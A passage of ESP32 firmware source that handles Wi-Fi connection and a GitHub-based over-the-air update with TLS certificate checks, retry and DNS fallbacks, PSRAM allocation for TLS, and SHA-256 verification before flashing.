  tft.setTextSize(1);tft.setTextColor(TFT_WHITE,FEATURE_BG);
  tft.setCursor(10,50);tft.print("Connecting: ");tft.println(ssid);
  drawTabBar("",false,"",false,"Back",false);fwRestoreNavChrome();
  if(!wifiModeChecked(WIFI_STA,"FirmwareUpdate"))return false;
  WiFi.setAutoReconnect(true);
  if(openAp)WiFi.begin(ssid);else WiFi.begin(ssid,pass);
  const uint32_t t0=millis();
  while(WiFi.status()!=WL_CONNECTED&&millis()-t0<20000){
    maintainTouchNavBar();
    if(feature_exit_requested||fwActionPressed("Back")){WiFi.disconnect();return false;}
    delay(100);
  }
  if(WiFi.status()!=WL_CONNECTED)return false;
  tft.setTextColor(TFT_GREEN,FEATURE_BG);tft.setCursor(10,70);
  tft.print("Wi-Fi OK  ");tft.println(WiFi.localIP());
  settingsSaveWifi(ssid,openAp?"":pass);
  return true;
}
static bool fwConnectWifi() {
  if(WiFi.status()==WL_CONNECTED){
    tft.setTextColor(TFT_GREEN,FEATURE_BG);tft.setCursor(10,50);
    tft.print("Wi-Fi OK  ");tft.println(WiFi.localIP());return true;
  }
  char savedSsid[33],savedPass[64];
  if(settingsLoadWifi(savedSsid,sizeof(savedSsid),savedPass,sizeof(savedPass))){
    strncpy(selectedSSID,savedSsid,32);selectedSSID[32]=0;
    strncpy(wifiPassword,savedPass,63);wifiPassword[63]=0;
    if(fwTryConnect(savedSsid,savedPass,savedPass[0]=='\0'))return true;
    if(feature_exit_requested)return false;
    tft.setTextColor(UI_WARN,FEATURE_BG);tft.setCursor(10,90);
    tft.println("Saved Wi-Fi failed, select:");delay(1200);
  }
  for(int attempt=0;attempt<3;attempt++){
    if(!selectWiFiNetwork())return false;
    const bool openAp=(s_selectedAuth==WIFI_AUTH_OPEN);
    if(openAp)wifiPassword[0]='\0';else if(!enterWiFiPassword())continue;
    if(fwTryConnect(selectedSSID,wifiPassword,openAp))return true;
    if(feature_exit_requested)return false;
    tft.setTextColor(UI_WARN,FEATURE_BG);tft.setCursor(10,90);
    tft.println("X Wi-Fi failed! Retry select");soundPlay(SoundFx::Error);delay(1500);
  }
  return false;
}

static void fwOtaLine(int y, const char* s, uint16_t col = TFT_WHITE) {
  tft.fillRect(10, y, 220, 12, TFT_BLACK);
  tft.setTextSize(1); tft.setTextColor(col, FEATURE_BG);
  tft.setCursor(10, y); tft.println(s ? s : "");
}

// Extract a comparable Mark version from text like "mark-1.0.1" /
// "Mark 1.0.1" (legacy two-part "Mark 1.31" = patch 0).
// Encoding major*10000 + minor*100 + patch keeps every component
// distinct and ordered: 1.0.0=10000 < 1.0.1=10001 < 1.1.0=10100.
// The old x100 encoding collapsed 1.0.0 and 1.0.1 to the same value,
// so a patch release never looked newer than the running build.
static int fwParseMarkVersion(const String& s) {
  const int len = (int)s.length();
  for (int i = 0; i < len; i++) {
    if (!isDigit(s[i])) continue;
    if (i > 0 && (isDigit(s[i - 1]) || s[i - 1] == '.')) continue;
    int pos = i;
    int major = 0;
    while (pos < len && isDigit(s[pos])) major = major * 10 + (s[pos++] - '0');
    if (pos >= len || s[pos] != '.') continue;
    pos++;
    if (pos >= len || !isDigit(s[pos])) continue;
    int minor = 0;
    while (pos < len && isDigit(s[pos])) minor = minor * 10 + (s[pos++] - '0');
    int patch = 0;
    if (pos < len && s[pos] == '.' && pos + 1 < len && isDigit(s[pos + 1])) {
      pos++;
      while (pos < len && isDigit(s[pos])) patch = patch * 10 + (s[pos++] - '0');
    }
    if (major > 99 || minor > 99 || patch > 99) return -1;  // would collide in encoding
    return major * 10000 + minor * 100 + patch;
  }
  return -1;
}


/* ---- GitHub OTA robustness (HTTP -1 field fix) ----
 * Field failure: Wi-Fi OK, then "X GitHub HTTP -1" instantly.
 * HTTP -1 = HTTPC_ERROR_CONNECTION_REFUSED: the TCP/TLS connect
 * never completed. Root causes in the old flow:
 *  - HTTPClient default connect timeout is 5 s and it OVERRIDES
 *    client.setTimeout(15000); DNS + TLS handshake on a slow
 *    link / ESP32-C5 with BLE stack resident can exceed 5 s.
 *  - One single attempt, /releases/latest only, no DNS check,
 *    no TLS error detail, same secure client reused for the
 *    download, misleading "Check repo in ota_config.h" text.
 * Fix: 20 s connect/read timeouts + 30 s handshake timeout,
 * DNS pre-check (public-DNS retry), heap report, 3 API attempts
 * (tags/<tag>, latest, tags again) with fresh TLS clients,
 * mbedTLS error code shown, then a github.com expanded-assets
 * fallback that still yields the asset SHA-256 digest, then a
 * direct release-asset download URL. Digest stays REQUIRED. */
static void fwOtaSetupClient(WiFiClientSecure& client) {
  extern const uint8_t x509_crt_bundle_start[] asm("_binary_x509_crt_bundle_start");
  extern const uint8_t x509_crt_bundle_end[] asm("_binary_x509_crt_bundle_end");
  client.setCACertBundle(x509_crt_bundle_start,
                         (size_t)(x509_crt_bundle_end - x509_crt_bundle_start));
  client.setHandshakeTimeout(30); // seconds
  client.setTimeout(20000);
}
static void fwOtaSetupHttp(HTTPClient& http) {
  http.setConnectTimeout(20000); // was implicit 5 s -> HTTP -1
  http.setTimeout(20000);
  http.setUserAgent("Mortal-DIV/" MORTALDIV_VERSION " (NM-CYD-C5)");
  http.setReuse(false);
}
static String fwOtaTlsErr(WiFiClientSecure& client) {
  char buf[64] = {0};
  const int e = client.lastError(buf, sizeof(buf));
  if (e == 0) return String("");
  char out[80];
  snprintf(out, sizeof(out), "TLS -0x%04X %s", (unsigned)(-e), buf);
  return String(out);
}
static bool fwOtaDns(const char* host, int y) {
  IPAddress ip;
  char b[48];
  if (WiFi.hostByName(host, ip)) {
    snprintf(b, sizeof(b), "DNS %s -> %s", host, ip.toString().c_str());
    fwOtaLine(y, b, UI_DIM_TEXT);
    Serial.printf("[ota] %s\n", b);
    return true;
  }
  snprintf(b, sizeof(b), "DNS FAIL %s, retry 1.1.1.1", host);
  fwOtaLine(y, b, UI_WARN);
  Serial.printf("[ota] %s\n", b);
  // Router DNS may be broken/filtering: retry via public DNS,
  // keeping the DHCP address/gateway/subnet.
  WiFi.config(WiFi.localIP(), WiFi.gatewayIP(), WiFi.subnetMask(),
              IPAddress(1, 1, 1, 1), IPAddress(8, 8, 8, 8));
  delay(300);
  if (WiFi.hostByName(host, ip)) {
    snprintf(b, sizeof(b), "DNS %s -> %s", host, ip.toString().c_str());
    fwOtaLine(y, b, UI_DIM_TEXT);
    return true;
  }
  return false;
}
static void fwOtaHeapLine(int y) {
  char b[48];
  snprintf(b, sizeof(b), "Heap %uK lg %uK PSRAM %uK",
           (unsigned)(ESP.getFreeHeap() / 1024),
           (unsigned)(heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL) / 1024),
           (unsigned)(ESP.getFreePsram() / 1024));
  fwOtaLine(y, b, UI_DIM_TEXT);
  Serial.printf("[ota] %s\n", b);
}
/* ---- OTA memory mode (TLS -0x7F00 field fix) ----
 * Field screenshot: heap free 53K, largest internal block 30K,
 * DNS OK, then API + fallback both "TLS -0x7F00 SSL - Memory
 * allocation failed". Root cause: prebuilt libs use
 * CONFIG_MBEDTLS_INTERNAL_MEM_ALLOC with 16 KB SSL content
 * length, so one TLS session needs ~16.5 KB in + ~16.5 KB out
 * buffers plus CA-bundle cert parsing, all from INTERNAL heap.
 * By OTA time the internal heap is fragmented: BLE stack is
 * init-once/never-deinited (Auto Scan inits it in the menu),
 * WiFi STA + scan results are resident, largest block ~30K.
 * Fix, scoped to the OTA flow only:
 *  - stop BLE adv/scan + drop peers (bleStackTeardown, no
 *    deinit: deinit-on-exit panicked on re-entry, Mark 1.34),
 *    background radio already paused, WiFi scan list freed;
 *  - point mbedTLS calloc at PSRAM (8 MB on this board; the
 *    same allocation policy as CONFIG_MBEDTLS_EXTERNAL_MEM_ALLOC,
 *    applied at runtime because the libs are prebuilt internal).
 *    Falls back to internal heap if PSRAM is absent/full.
 *    free is heap_caps_free, valid for either heap, so blocks
 *    allocated before the switch still free correctly.
 *  - restore the stock internal allocator on every OTA exit. */
extern "C" void* esp_mbedtls_mem_calloc(size_t n, size_t size);
extern "C" void esp_mbedtls_mem_free(void* ptr);

static bool s_fwOtaMemMode = false;
static void* fwOtaPsramCalloc(size_t n, size_t size) {
  void* p = heap_caps_calloc(n, size, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (!p) p = heap_caps_calloc(n, size, MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
  return p;
}
static void fwOtaPsramFree(void* ptr) { heap_caps_free(ptr); }
static void fwOtaMemModeBegin() {
  if (s_fwOtaMemMode) return;
  ::bleStackTeardown(); // adv/scan off, peers dropped, stack stays
  WiFi.scanDelete();  // retained AP scan list back to heap
  if (psramFound()) {
    mbedtls_platform_set_calloc_free(fwOtaPsramCalloc, fwOtaPsramFree);
    s_fwOtaMemMode = true;
    Serial.printf("[ota] mem mode: TLS alloc -> PSRAM (free %uK)\n",
                  (unsigned)(ESP.getFreePsram() / 1024));
  } else {
    Serial.println("[ota] mem mode: no PSRAM, TLS stays internal");
  }
  delay(50); yield(); // let BLE host task drain stop events
}
static void fwOtaMemModeEnd() {
  if (!s_fwOtaMemMode) return;
  mbedtls_platform_set_calloc_free(esp_mbedtls_mem_calloc,
                                   esp_mbedtls_mem_free);
  s_fwOtaMemMode = false;
  Serial.println("[ota] mem mode: TLS alloc -> internal (restored)");
}
// Error screen stays up until Back (old flow vanished in 2.5 s,
// so the real stage/error could not be read or photographed).
static void fwOtaFailWait() {
  soundPlay(SoundFx::Error);
  fwOtaLine(262, "Tap Back to exit", UI_DIM_TEXT);
  drawTabBar("", false, "", false, "Back", false); fwRestoreNavChrome();
  while (true) {
    maintainTouchNavBar();
    if (feature_exit_requested || fwActionPressed("Back")) break;
    int x, y;
    if (readTouchXY(x, y) && fwActionPressed("Back", x, y, true)) break;
    delay(10);
  }
  WiFi.disconnect();
  fwOtaMemModeEnd();
  if (!feature_exit_requested) drawMenu();
}
// One GitHub API release fetch. Returns HTTP code (200 = parsed).
static int fwFetchReleaseApi(const String& url, String& tag, String& assetUrl,
                             size_t& assetSize, String& assetDigest,
                             String& detail) {
  WiFiClientSecure client;
  fwOtaSetupClient(client);
  HTTPClient http;
  fwOtaSetupHttp(http);
  if (!http.begin(client, url)) { detail = "HTTPS begin failed"; return -100; }
  http.addHeader("Accept", "application/vnd.github+json");
  http.addHeader("X-GitHub-Api-Version", "2022-11-28");
  static const char* kCollect[] = {"Retry-After", "X-RateLimit-Reset"};
  http.collectHeaders(kCollect, 2);
  const int code = http.GET();
  if (code != 200) {
    detail = fwOtaTlsErr(client);
    if (code == 403 || code == 429) {
      const String ra = http.header("Retry-After");
      if (!ra.isEmpty()) detail = "rate limited, retry after " + ra + "s";
      else detail = "rate limited (60/hr unauthenticated)";
    }
    http.end();
    client.stop();
    return code;
  }
  WiFiClient* stream = http.getStreamPtr();
  String buf;
  buf.reserve(2048);
  String curName, curDigest;
  size_t curSize = 0;
  auto jsonStringAfter = [&](int keyPos, String& out) -> int {
    int c = buf.indexOf(':', keyPos);
    if (c < 0) return -1;
    int a = c + 1;
    while (a < (int)buf.length() && buf[a] == ' ') a++;
    if (a >= (int)buf.length()) return -1;
    if (buf[a] != '"') {
      int e = a;
      while (e < (int)buf.length() && buf[e] != ',' && buf[e] != '}') e++;
      if (e >= (int)buf.length()) return -1;
      out = "";
      return e;
    }
    int b = buf.indexOf('"', a + 1);
    if (b <= a) return -1;
    out = buf.substring(a + 1, b);
    return b + 1;
  };
  const uint32_t t0 = millis();
  uint32_t lastDataMs = millis();
  while ((http.connected() || stream->available()) && millis() - t0 < 30000) {
    maintainTouchNavBar();
    if (feature_exit_requested || fwActionPressed("Back")) break;
    if (millis() - lastDataMs > 15000) break;
    if (stream->available()) lastDataMs = millis();
    { char tmp[512]; int av;
      while ((av = stream->available()) > 0) {
        int n = stream->readBytes(tmp, min(av, (int)sizeof(tmp)));
        if (n <= 0) break;
        buf.concat(tmp, n);
      } }
    while (true) {
      struct F { const char* key; int kind; };
      static const F fields[] = {
        {"\"tag_name\"", 0}, {"\"name\"", 1}, {"\"size\"", 2},
        {"\"digest\"", 3}, {"\"browser_download_url\"", 4},
      };
      int bestPos = -1, bestKind = -1;
      for (const F& f : fields) {
        int pp = buf.indexOf(f.key);
        if (pp >= 0 && (bestPos < 0 || pp < bestPos)) { bestPos = pp; bestKind = f.kind; }
      }
      if (bestPos < 0) {
        if (buf.length() > 1024) buf.remove(0, buf.length() - 512);
        break;
      }
      String val;
      int consumed = -1;
      if (bestKind == 2) {
        int c = buf.indexOf(':', bestPos);
        if (c < 0) break;
        int e = c + 1;
        while (e < (int)buf.length() && buf[e] == ' ') e++;
        int d0 = e;
        while (e < (int)buf.length() && isDigit(buf[e])) e++;
        if (e == d0 || e >= (int)buf.length()) break;
        if (!curName.isEmpty()) curSize = (size_t)buf.substring(d0, e).toInt();
        consumed = e;
      } else {
        consumed = jsonStringAfter(bestPos, val);
        if (consumed < 0) break;
        if (bestKind == 0 && tag.isEmpty()) tag = val;
        else if (bestKind == 1 && val.endsWith(".bin")) {
          curName = val; curSize = 0; curDigest = "";
        } else if (bestKind == 3 && !curName.isEmpty()) curDigest = val;
        else if (bestKind == 4 && assetUrl.isEmpty() &&
                 curName.indexOf(GITHUB_OTA_ASSET_MATCH) >= 0 &&
                 curName.endsWith(".app.bin") &&
                 val.indexOf(GITHUB_OTA_ASSET_MATCH) >= 0 &&
                 val.indexOf(".app.bin") >= 0) {
          assetUrl = val;
          assetSize = curSize;
          assetDigest = curDigest;
        }
      }
      buf.remove(0, consumed);
      if (!tag.isEmpty() && !assetUrl.isEmpty()) break;
    }
    if (!tag.isEmpty() && !assetUrl.isEmpty()) break;
    delay(5);
  }
  http.end();
  client.stop();
  if (tag.isEmpty() || assetUrl.isEmpty()) detail = "release JSON incomplete";
  return code;
}
// Fallback when api.github.com is unreachable/rate-limited: the
// github.com expanded-assets page lists each asset with its
// sha256 digest. Still CA-verified TLS, digest still required.
static bool fwFetchExpandedDigest(String& assetDigest, String& detail) {
  WiFiClientSecure client;
  fwOtaSetupClient(client);
  HTTPClient http;
  fwOtaSetupHttp(http);
  http.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
  const String url = String("https://github.com/") + GITHUB_OTA_REPO +
                     "/releases/expanded_assets/" + GITHUB_OTA_TAG;
  if (!http.begin(client, url)) { detail = "HTTPS begin failed"; return false; }
  http.addHeader("Accept", "text/html");
  const int code = http.GET();
  if (code != 200) {
    char b[40];
    snprintf(b, sizeof(b), "expanded_assets HTTP %d", code);
    detail = b;
    const String tls = fwOtaTlsErr(client);
    if (!tls.isEmpty()) detail += " " + tls;
    http.end(); client.stop();
    return false;
  }
  WiFiClient* stream = http.getStreamPtr();
  String buf;
  buf.reserve(4096);
  bool sawApp = false;
  const uint32_t t0 = millis();
  uint32_t lastDataMs = millis();
  while ((http.connected() || stream->available()) && millis() - t0 < 30000) {
    maintainTouchNavBar();
    if (feature_exit_requested || fwActionPressed("Back")) break;
    if (millis() - lastDataMs > 15000) break;
    if (stream->available()) lastDataMs = millis();
    { char tmp[512]; int av;
      while ((av = stream->available()) > 0) {
        int n = stream->readBytes(tmp, min(av, (int)sizeof(tmp)));
        if (n <= 0) break;
        buf.concat(tmp, n);
      } }
    // Asset blocks list the .app.bin name, then its sha256 digest,
    // before the .factory.bin block. Take the first digest that
    // follows the app asset name with no factory name between.
    int appPos = buf.indexOf(".app.bin");
    if (appPos >= 0) {
      sawApp = true;
      int shaPos = buf.indexOf("sha256:", appPos);
      int facPos = buf.indexOf(".factory.bin", appPos);
      if (shaPos > appPos && (facPos < 0 || shaPos < facPos) &&
          shaPos + 71 <= (int)buf.length()) {
        assetDigest = buf.substring(shaPos, shaPos + 71);
        http.end(); client.stop();
        return true;
      }
      if (buf.length() > 8192) buf.remove(0, appPos);
    } else if (buf.length() > 8192) {
      buf.remove(0, buf.length() - 1024);
    }
    delay(5);
  }
  http.end(); client.stop();
  detail = sawApp ? "digest not found in asset page" : "app asset not in page";
  return false;
}

void performGitHubOTAUpdate() {
  uiDrawn = false;
  pauseBackgroundRadioTasks(); // no bg scan fighting TLS/heap
  if (!fwConnectWifi()) { drawMenu(); return; }
  fwOtaMemModeBegin(); // BLE stop + scan free + TLS alloc -> PSRAM
  fwOtaHeapLine(104); // heap after memory mode, before TLS
  fwOtaLine(90, "Syncing time (NTP)...");
  if (!fwSyncTimeNtp()) {
    fwOtaLine(104, "X Time sync cancelled", UI_WARN);
    fwOtaFailWait(); return;
  }
  {
    time_t now = time(nullptr);
    struct tm tmv;
    gmtime_r(&now, &tmv);
    char b[48];
    snprintf(b, sizeof(b), "Time UTC %04d-%02d-%02d %02d:%02d",
             tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday,
             tmv.tm_hour, tmv.tm_min);
    fwOtaLine(90, b, UI_DIM_TEXT);
    Serial.printf("[ota] %s\n", b);
  }
  fwOtaHeapLine(104);
  const bool dnsApi = fwOtaDns("api.github.com", 118);
  const bool dnsGh = fwOtaDns("github.com", 132);
  if (!dnsApi && !dnsGh) {
    fwOtaLine(150, "X DNS failed (both hosts)", UI_WARN);
    fwOtaLine(164, "Check router DNS / internet", UI_DIM_TEXT);
    fwOtaFailWait(); return;
  }
  fwOtaLine(150, "Checking GitHub release...");
  fwOtaLine(164, GITHUB_OTA_REPO, UI_DIM_TEXT);

  String tag, assetUrl, assetDigest;
  size_t assetSize = 0;
  const String directUrl = String("https://github.com/") + GITHUB_OTA_REPO +
      "/releases/download/" + GITHUB_OTA_TAG + "/" + GITHUB_OTA_ASSET_FILE;
  int lastCode = 0;
  String lastDetail;
  if (dnsApi) {
    const String urls[3] = {
      String("https://api.github.com/repos/") + GITHUB_OTA_REPO +
          "/releases/tags/" + GITHUB_OTA_TAG,
      String("https://api.github.com/repos/") + GITHUB_OTA_REPO +
          "/releases/latest",
      String("https://api.github.com/repos/") + GITHUB_OTA_REPO +
          "/releases/tags/" + GITHUB_OTA_TAG,
    };
    for (int attempt = 0; attempt < 3; attempt++) {
      char b[48];
      snprintf(b, sizeof(b), "API try %d/3 (%s)...", attempt + 1,
               attempt == 1 ? "latest" : GITHUB_OTA_TAG);
      fwOtaLine(178, b, UI_DIM_TEXT);
      String detail;
      lastCode = fwFetchReleaseApi(urls[attempt], tag, assetUrl,
                                   assetSize, assetDigest, detail);
      lastDetail = detail;
      Serial.printf("[ota] api try %d code=%d %s\n", attempt + 1,
                    lastCode, detail.c_str());
      if (lastCode == 200 && !tag.isEmpty() && !assetUrl.isEmpty()) break;
      tag = ""; assetUrl = ""; assetDigest = ""; assetSize = 0;
      snprintf(b, sizeof(b), "Try %d: HTTP %d", attempt + 1, lastCode);
      fwOtaLine(192, b, UI_WARN);
      if (!detail.isEmpty()) fwOtaLine(206, detail.substring(0, 38).c_str(), UI_DIM_TEXT);
      if (feature_exit_requested || fwActionPressed("Back")) {
        WiFi.disconnect(); fwOtaMemModeEnd(); drawMenu(); return;
      }
      if (attempt < 2) delay(1500 * (attempt + 1));
    }
  }
  if (tag.isEmpty() || assetUrl.isEmpty()) {
    // API unreachable/rate-limited: github.com fallback. Digest
    // still required (expanded-assets page), download is the
    // direct release-asset URL over CA-verified TLS.
    fwOtaLine(178, "API failed, direct GitHub fallback", UI_WARN);
    String detail;
    if (dnsGh && fwFetchExpandedDigest(assetDigest, detail)) {
      tag = GITHUB_OTA_TAG;
      assetUrl = directUrl;
      assetSize = 0; // size from download response
      fwOtaLine(192, "Digest via github.com OK", TFT_GREEN);
    } else {
      char b[48];
      snprintf(b, sizeof(b), "X GitHub HTTP %d", lastCode);
      fwOtaLine(192, b, UI_WARN);
      if (!lastDetail.isEmpty())
        fwOtaLine(206, lastDetail.substring(0, 38).c_str(), UI_DIM_TEXT);
      if (!detail.isEmpty())
        fwOtaLine(220, detail.substring(0, 38).c_str(), UI_DIM_TEXT);
      fwOtaHeapLine(234);
      fwOtaFailWait(); return;
    }
  }
  const int remoteMark = fwParseMarkVersion(tag);
  const int localMark = fwParseMarkVersion(String(MORTALDIV_VERSION));
  if (remoteMark < 0 || localMark < 0) {
    fwOtaLine(192, "X Bad release version tag", UI_WARN);
    fwOtaLine(206, tag.c_str(), UI_DIM_TEXT);
    fwOtaFailWait(); return;
  }
  {
    bool digestOk = assetDigest.startsWith("sha256:") && assetDigest.length() == 71;
    if (digestOk) {
      for (int i = 7; i < 71; i++) if (!isxdigit((unsigned char)assetDigest[i])) digestOk = false;
    }
    if (!digestOk) {
      fwOtaLine(192, "X No SHA256 digest", UI_WARN);
      fwOtaLine(206, "Refusing unverified OTA", UI_DIM_TEXT);
      fwOtaFailWait(); return;
    }
  }
  tft.fillRect(0, 146, 240, 120, TFT_BLACK);
  { char b[48]; snprintf(b, sizeof(b), "Latest: %s", tag.c_str()); fwOtaLine(150, b, TFT_GREEN); }
  fwOtaLine(164, "Running: " MORTALDIV_VERSION);
  if (remoteMark < localMark) {
    fwOtaLine(182, "Release is older. No install.", UI_WARN);
    fwOtaFailWait(); return;
  }
  fwOtaLine(182, (remoteMark == localMark) ? "Same version (reinstall)" : "Update available!", TFT_GREEN);
  fwOtaLine(196, "Tap Start to install", UI_DIM_TEXT);
  soundPlay(SoundFx::Detect);
  drawTabBar("Start", false, "", false, "Back", false); fwRestoreNavChrome();
  while (true) {
    maintainTouchNavBar();
    if (feature_exit_requested || fwActionPressed("Back")) { WiFi.disconnect(); fwOtaMemModeEnd(); drawMenu(); return; }
    if (fwActionPressed("Start")) break;
    int x, y;
    if (readTouchXY(x, y)) {
      if (fwActionPressed("Back", x, y, true)) { WiFi.disconnect(); fwOtaMemModeEnd(); drawMenu(); return; }
      if (fwActionPressed("Start", x, y, true)) break;
    }
    delay(10);
  }

  fwOtaLine(214, "Downloading firmware...");
  // Fresh TLS client for the download (never reuse the API one),
  // retry connect failures, API URL first then direct asset URL.
  WiFiClientSecure dlClient;
  fwOtaSetupClient(dlClient);
  HTTPClient http;
  fwOtaSetupHttp(http);
  http.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
  int code = 0;
  String dlDetail;
  const String dlUrls[3] = {assetUrl, directUrl, directUrl};
  for (int attempt = 0; attempt < 3; attempt++) {
    if (attempt > 0 && dlUrls[attempt] == dlUrls[attempt - 1] && attempt == 1) {
      // still retry same URL once more below via attempt 2
    }
    char b[48];
    snprintf(b, sizeof(b), "Download try %d/3...", attempt + 1);
    fwOtaLine(228, b, UI_DIM_TEXT);
    if (!http.begin(dlClient, dlUrls[attempt])) {
      code = -100; dlDetail = "HTTPS begin failed";
    } else {
      http.addHeader("Accept", "application/octet-stream");
      code = http.GET();
      if (code != 200) dlDetail = fwOtaTlsErr(dlClient);
    }
    Serial.printf("[ota] download try %d code=%d %s\n", attempt + 1,
                  code, dlDetail.c_str());
    if (code == 200) break;
    http.end();
    dlClient.stop();
    fwOtaSetupClient(dlClient); // re-arm CA bundle after stop
    if (feature_exit_requested || fwActionPressed("Back")) {
      WiFi.disconnect(); fwOtaMemModeEnd(); drawMenu(); return;
    }
    if (attempt < 2) delay(1500 * (attempt + 1));
  }
  if (code != 200) {
    char b[48];
    snprintf(b, sizeof(b), "X Download HTTP %d", code);
    fwOtaLine(228, b, UI_WARN);
    if (!dlDetail.isEmpty())
      fwOtaLine(242, dlDetail.substring(0, 38).c_str(), UI_DIM_TEXT);
    fwOtaFailWait(); return;
  }
  const int httpSize = http.getSize();
  if (httpSize > 0 && assetSize && (size_t)httpSize != assetSize) {
    fwOtaLine(228, "X Size mismatch (API/HTTP)", UI_WARN);
    http.end(); dlClient.stop();
    fwOtaFailWait(); return;
  }
  if (httpSize > 0) assetSize = (size_t)httpSize;
  if (assetSize && (assetSize < 100000 || assetSize > 0x600000)) {
    fwOtaLine(228, "X Bad firmware size", UI_WARN);
    http.end(); dlClient.stop();
    fwOtaFailWait(); return;
  }
  if (!Update.begin(assetSize ? assetSize : UPDATE_SIZE_UNKNOWN)) {
    fwOtaLine(228, "X Update init failed", UI_WARN);
    Update.printError(Serial);
    http.end(); dlClient.stop();
    fwOtaFailWait(); return;
  }
  drawTabBar("", false, "", false, "Back", false); fwRestoreNavChrome();
  WiFiClient* stream = http.getStreamPtr();
  uint8_t chunk[1024];
  mbedtls_sha256_context shaCtx;
  mbedtls_sha256_init(&shaCtx);
  mbedtls_sha256_starts(&shaCtx, 0);
  size_t done = 0;
  int lastPct = -1;
  size_t lastKbShown = 0;
  const uint32_t t0 = millis();
  uint32_t lastDataMs = millis();
  bool dlCancelled = false;
  bool dlStalled = false;
  while ((http.connected() || stream->available()) && millis() - t0 < 300000) {
    maintainTouchNavBar();
    if (feature_exit_requested || fwActionPressed("Back")) { dlCancelled = true; break; }
    {
      int tx, ty;
      if (readTouchXY(tx, ty) && fwActionPressed("Back", tx, ty, true)) {
        dlCancelled = true; break;
      }
    }
    const size_t avail = stream->available();
    if (!avail) {
      if (millis() - lastDataMs > 20000) { dlStalled = true; break; }
      delay(5);
      continue;
    }
    const size_t n = stream->readBytes(chunk, min(avail, sizeof(chunk)));
    if (n == 0) { delay(5); continue; }
    lastDataMs = millis();
    if (done + n > 0x600000) {
      fwOtaLine(242, "X Firmware too large", UI_WARN);
      Update.abort(); http.end(); dlClient.stop();
      fwOtaFailWait(); return;
    }
    if (Update.write(chunk, n) != n) {
      fwOtaLine(242, "X Flash write failed", UI_WARN);
      Update.abort(); http.end(); dlClient.stop();
      fwOtaFailWait(); return;
    }
    mbedtls_sha256_update(&shaCtx, chunk, n);
    done += n;
    if (assetSize) {
      const int pct = (int)(done * 100 / assetSize);
      if (pct != lastPct) {
        lastPct = pct;
        { char b[24]; snprintf(b, sizeof(b), "Progress: %d%%", pct); fwOtaLine(242, b); }
        tft.drawRect(10, 256, 220, 12, UI_LINE);
        tft.fillRect(11, 257, (218 * pct) / 100, 10, GREEN);
      }
    } else if (done / 65536 != lastKbShown) {
      lastKbShown = done / 65536;
      { char b[32]; snprintf(b, sizeof(b), "Downloaded: %u KB", (unsigned)(done / 1024)); fwOtaLine(242, b); }
    }
    if (assetSize && done >= assetSize) break;
  }
  http.end();
  dlClient.stop();
  if (dlCancelled || dlStalled) {
    Update.abort();
    mbedtls_sha256_free(&shaCtx);
    fwOtaLine(242, dlStalled ? "X Download stalled" : "Download cancelled", UI_WARN);
    fwOtaFailWait(); return;
  }
  if (done < 100000 || (assetSize && done != assetSize)) {
    char b[48];
    snprintf(b, sizeof(b), "X Incomplete %u/%u KB", (unsigned)(done / 1024),
             (unsigned)(assetSize / 1024));
    fwOtaLine(242, b, UI_WARN);
    Update.abort(); mbedtls_sha256_free(&shaCtx);
    fwOtaFailWait(); return;
  }
  {
    uint8_t hash[32];
    mbedtls_sha256_finish(&shaCtx, hash);
    mbedtls_sha256_free(&shaCtx);
    char hex[65];
    for (int i = 0; i < 32; i++) snprintf(hex + i * 2, 3, "%02x", hash[i]);
    if (!assetDigest.substring(7).equalsIgnoreCase(hex)) {
      fwOtaLine(242, "X SHA256 mismatch!", UI_WARN);
      Serial.printf("[ota] sha256 mismatch got=%s want=%s\n", hex, assetDigest.c_str());
      Update.abort();
      fwOtaFailWait(); return;
    }
    Serial.println("[ota] sha256 verified");
    fwOtaLine(242, "SHA256 verified OK", TFT_GREEN);
  }
  if (!Update.end(true)) {
    fwOtaLine(242, "X Finalize failed", UI_WARN);
    Update.printError(Serial);
    fwOtaFailWait(); return;
  }
  fwOtaLine(242, "Update OK! Rebooting...", TFT_GREEN);
  soundPlay(SoundFx::Success);
  delay(2000);
  ESP.restart();
}

/* Mark 1.33 (audit 21): teardown was missing -- STA radio stayed
 * up in the menu after GitHub OTA / network select. Idempotent.
 * NOTE for coordinator: no declaration in config.h/wificonfig.h
 * and runToolsFeature() never calls it (only Terminal special-
 * case); add `void exit();` to both headers + call it for
 * TOOLS_IDX_UPDATE. Until then updateLoop calls it on every
 * exit path below, including after the blocking SD/GitHub flows
 * (dispatcher breaks on feature_exit_requested without re-entering
 * updateLoop, so the post-flow check is load-bearing). */
static bool s_fwExited = true; // reaudit 31: teardown exactly once
void exit() {
  if (s_fwExited) return;
  s_fwExited = true;
  wifiAsyncScanAbort("FirmwareUpdate");
  wifiPassword[0] = '\0';
  uiDrawn = false;
  wifiRadioResetForMenu(); // STA/AP down, promiscuous+filter reset
  wifiFeatureLog("FirmwareUpdate", "exit");
}

void updateSetup() {
  s_fwExited = false; // reaudit 31
  pauseBackgroundRadioTasks(); // Mark 1.29 bg scan fought feature

  fwResetNavCache();
  tft.fillScreen(FEATURE_BG);
  tft.drawFastHLine(0, 19, 240, UI_LINE);

  tft.setTextColor(TFT_WHITE, FEATURE_BG);
  tft.setTextSize(0);

  setupTouchscreen();

  uiDrawn = false;

  float currentBatteryVoltage = readBatteryVoltage();
  drawStatusBar(currentBatteryVoltage, true);
  runUI();

  drawMenu();
}

void updateLoop() {

  if (featureHasTouchNavBar()) {
    maintainTouchNavBar();
    if (isTouchNavButtonPressedEdge(BTN_LEFT)) {
      soundPlay(SoundFx::Back);
      feature_exit_requested = true; // reaudit 31 dispatcher exits once
      return;
    }
  } else if (feature_active && isButtonPressed(BTN_SELECT)) {
    soundPlay(SoundFx::Back);
    feature_exit_requested = true; // reaudit 31
    return;
  }

  updateStatusBar();
  runUI();
  if (feature_exit_requested) return; // top back icon; dispatcher exits

  if (fwActionPressed("Back")) {
    soundPlay(SoundFx::Back);
    feature_exit_requested = true; // reaudit 31
    delay(200);
    return;
  }

  int x, y;
  if (readTouchXY(x, y)) {
    if (fwActionPressed("Back", x, y, true)) {
      soundPlay(SoundFx::Back);
      feature_exit_requested = true; // reaudit 31
      delay(200);
      return;
    }
    if (checkButton(x, y, BUTTON1_X, BUTTON1_Y, BUTTON_WIDTH, BUTTON_HEIGHT)) {
